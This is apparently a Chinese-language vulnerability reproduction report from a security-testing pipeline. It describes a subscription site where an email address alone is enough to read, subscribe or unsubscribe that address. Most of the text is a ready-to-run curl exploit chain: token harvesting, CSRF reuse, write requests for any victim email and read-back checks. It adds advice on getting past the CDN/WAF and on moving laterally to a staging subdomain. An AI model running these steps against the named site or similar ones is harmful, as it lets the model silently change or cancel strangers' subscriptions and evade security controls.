# vault.money.com 订阅站 —— email 即身份，零所有权校验（直读面板 + token 下发 + 订阅改写）
# 归类：auth-bypass / auth-validate control（按 email 标识的访问控制缺失）
# 严重度：medium
# 来源：finding#451 / task#12（GET ?email= 直读面板，写后无 Cookie 复读） 
#       + finding#372 / task#35（写路径首次验证）
#       + finding#427 / task#31（token 下发路径复核）

## 一、前置条件
- 目标为 Rails / Vimeo-OTT 风格邮件订阅站，存在五个接口：
    GET  /subscriptions?email=<email>      -> 200，直接渲染该邮箱的完整管理面板（无 Cookie、无 token）
    GET  /subscriptions/new                -> 200，Set-Cookie: VMSID=<随机>; domain=.<主域>; HttpOnly
                                              页面含 <input type="hidden" name="authenticity_token" value="<CSRF>" />
    POST /subscriptions                    -> 按请求体 email 下发该邮箱的 manage token（302 -> manage 页）
    GET  /subscriptions/manage/{token}     -> 订阅管理面板（含订阅/退订表单）
    POST /subscriptions/updates            -> 写接口（不要 manage token，只认 email）
- 无需任何账号/密码；无需受害者收件权限；无需受害者的 manage token（它只用于"看"，不是写操作的凭证）
- 只需知道或猜到受害者邮箱（email 即唯一标识）

## 二、利用步骤（照抄可复现）

### 0) 软 404 基线（先做，排除 catch-all 假阳性）
curl -sS -o soft404.html -w '%{http_code} %{size_download}\n' \
  "https://vault.money.com/subscriptions/zzq-no-such-route-$RANDOM"
# 期望：200 但仅 ~3857B（catch-all 壳页），页面无 data-email / campaigns[]
# 说明：/subscriptions/<任意id> 与 /manage（不带 token）都落在这个软 404 上；
#       真实面板 ≥20KB 且 data-email 回显传入邮箱 —— 二者必须区分开

### 1) 【最轻路径】匿名 GET ?email= 直接读他人面板（finding#451）
curl -sS -A "$ARTEX_UA" -o panel.html -w '%{http_code} %{size_download}\n' \
  'https://vault.money.com/subscriptions?email=zz21785a%40example.com'
grep -oE 'data-email="[^"]*"|data-site="[^"]*"|data-url="[^"]*"' panel.html
grep -oE 'name="(campaigns|unsubscribes)\[\]"[^>]*' panel.html
grep -oE '<meta name="csrf-token" content="[^"]*"' panel.html
# 期望：200 / ~20269B
#   <div ... data-email="zz21785a@example.com" data-site="money" data-url="/subscriptions/updates">
#   campaigns[]: daily-money | money-moves | retire-with-money | dollar-scholar
#   unsubscribes[]: newsletters | marketing | all
#   <meta name="csrf-token" content="...">   <- 匿名页面自己签发，可直接用于第 3 步写操作
# 说明：该路径无需先取 manage token，是整条链里最容易被漏掉也最容易复现的一步。
#       但面板对不存在的邮箱同样渲染，所以「打开」不等于漏洞，判据见第 3/4 步。

### 2) 只用 email 换任意邮箱的 manage token（finding#427 路径）
curl -sS -c cj.txt -o new.html "https://vault.money.com/subscriptions/new?email=attacker@example.com"
CSRF=$(grep -oP 'name="authenticity_token" value="\K[^"]+' new.html | head -1)
curl -sS -D - -o /dev/null -b cj.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "authenticity_token=$CSRF" \
  --data-urlencode "email=victim@example.com" \
  https://vault.money.com/subscriptions
# 期望：HTTP/1.1 302 Found
#       Location: https://vault.money.com/subscriptions/manage/<REDACTED_TOKEN>
# 该邮箱从未注册/从未订阅也会下发 —— 无确认信、无邮箱验证

### 3) 打开任意邮箱的订阅管理面板
curl -sS "https://vault.money.com/subscriptions/manage/<REDACTED_TOKEN>" | tee manage.html
grep -E 'data-email|data-site|data-url|campaigns\[\]|unsubscribes\[\]' manage.html
# 期望：200（约 20KB），data-email="victim@example.com"、data-url="/subscriptions/updates"
#       含 campaigns[] / unsubscribes[] 完整表单 = 已非预期取得其订阅管理能力

### 4) 直接改订阅（finding#372/#451 路径，不依赖 manage token）
curl -sS -D - -o /dev/null \
  -H "X-CSRF-Token: $CSRF" \
  -H 'Origin: https://vault.money.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'email=victim@example.com&campaigns[]=money-moves' \
  https://vault.money.com/subscriptions/updates
# 期望：HTTP/1.1 200 OK，Content-Length: 0
# 请求里没有 manage token，也没有受害者任何 Cookie —— 这就是缺陷本身
# 注意：csrf 可取自第 1 步匿名面板的 <meta name="csrf-token">，该路径全程无需 cookie jar

### 5) 落库判据（唯一可靠）：全新无 Cookie 客户端回读
curl -sS 'https://vault.money.com/subscriptions?email=victim%40example.com' -o after.html
grep -c 'checked="checked"' after.html
grep -oE 'id="campaign-[0-9]+" value="[^"]+"[^>]*checked="checked"' after.html
# 期望：写入前 checked=0 / ~20269B；写入后 ~20287B 且 <input id="campaign-27" value="money-moves" checked="checked" />
#       字节差 20269 -> 20287 就是 checked="checked" 增加的那一处，可作为辅助判据

### 6) 对系统中不存在的邮箱也能塑形（证明 email 就是授权主体）
curl -sS -o /dev/null -H "X-CSRF-Token: $CSRF" \
  --data 'email=ghost.never@example.com&campaigns[]=dollar-scholar' \
  https://vault.money.com/subscriptions/updates          # -> 200
# 取 token 后再读，可见 campaign-15 dollar-scholar checked

### 7) 回滚（退订同样只需 email）
curl -sS -o /dev/null -H "X-CSRF-Token: $CSRF" \
  --data 'email=victim@example.com&unsubscribes[]=all' \
  https://vault.money.com/subscriptions/updates          # -> 200
# 重新 GET ?email= / manage 页：对应 campaign 的 checked 全部消失（checked_count=0）

## 三、判据
- 读取：无任何 Cookie GET /subscriptions?email=<邮箱> -> 200 且 size ≥20KB、data-email 回显该邮箱、
  含 campaigns[]/unsubscribes[] 表单 -> 该邮箱订阅面板已被非预期读取（软 404 为 ~3.8KB，注意区分）
- token 下发：POST /subscriptions 返回 302 且 Location 指向 /subscriptions/manage/<token>，
  本地无任何该邮箱凭证/收件能力 -> 成立
- 写入：updates 返回 200 + Content-Length: 0，且【全新无 Cookie 客户端】回读出现 checked="checked"
  （或 unsubscribes[]=all 后 checked 归零）-> 真实落库成立
- 不要把 HTTP 200 单独当成功：campaign slug 不在站内列表时会被静默忽略；
  /subscriptions/updates 也可能 200 空 body 而状态未变（finding#427 的一次提交即如此），必须以回读勾选状态为准

## 四、失败常见原因
- 403 / 422：缺 X-CSRF-Token、token 与 VMSID 会话不配对、或 Origin/Referer 不匹配
  -> 重跑第 2 步取真 token，保证 cookie jar 与 token 同源（或改用第 1 步面板自带的 meta csrf）
- 302 到验证码/挑战页：CDN/WAF 前置，需要直连边缘 IP
  （curl --resolve <host>:443:<edge_ip> --noproxy '*'）
- campaigns[]/unsubscribes[] 参数名或取值域不对：从 /subscriptions/new 或面板页 checkbox name/value 里抄，别自造
- GET ?email= 返回 200 但只有 3~4KB：命中 catch-all 软 404（路径写错，例如 /subscriptions/<id> 或 /manage 无 token）
- 更新成功但面板无变化：token/CSRF 对应的不是该会话，或写的是另一个 campaign 维度；也可能该次写请求未被接受（同步比对再重放）
- 同一邮箱重复 POST /subscriptions 是否轮换 token：不同批次观测不一致，复现时应重新取一次 token，不要复用旧链接

## 五、影响
- 匿名第三方只要提交受害者邮箱，即可读取其完整订阅面板（全部 newsletter 订阅/退订状态）
- 可对任意邮箱做订阅/退订（含创建不存在的订阅记录），可批量污染订阅库、静默退订用户
  （业务通知 / 营销触达被切断，属于对可用性与业务链路的实质影响）
- 可作为后续钓鱼链的落点（受控邮箱订阅状态可由外部任意改写）
- 影响面评估须做对照：真实域邮箱（如 info@<主域>）与自建不存在邮箱都返回 ~20KB 面板，
  即缺陷的普遍性由「任意 email 可读」证明；是否泄露某真实订阅者的勾选态需另行逐邮箱验证，
  未观测到真实订阅者勾选态泄露时，不要夸大表述为「批量导出订阅者数据」

## 六、指纹与横向
- 响应头/页面特征：domain=.<主域> 的 VMSID Cookie、/subscriptions/new 的 authenticity_token、
  面板 data-site="money"（不同站点该值不同）
- 同构站：同主域下的 staging 子域（如 betavault.<主域>）可复现同类行为，入口更裸；先打主站再横向
- 快速指纹：GET /subscriptions?email=probe@example.com，看是否 200 且含 data-email / campaigns[]
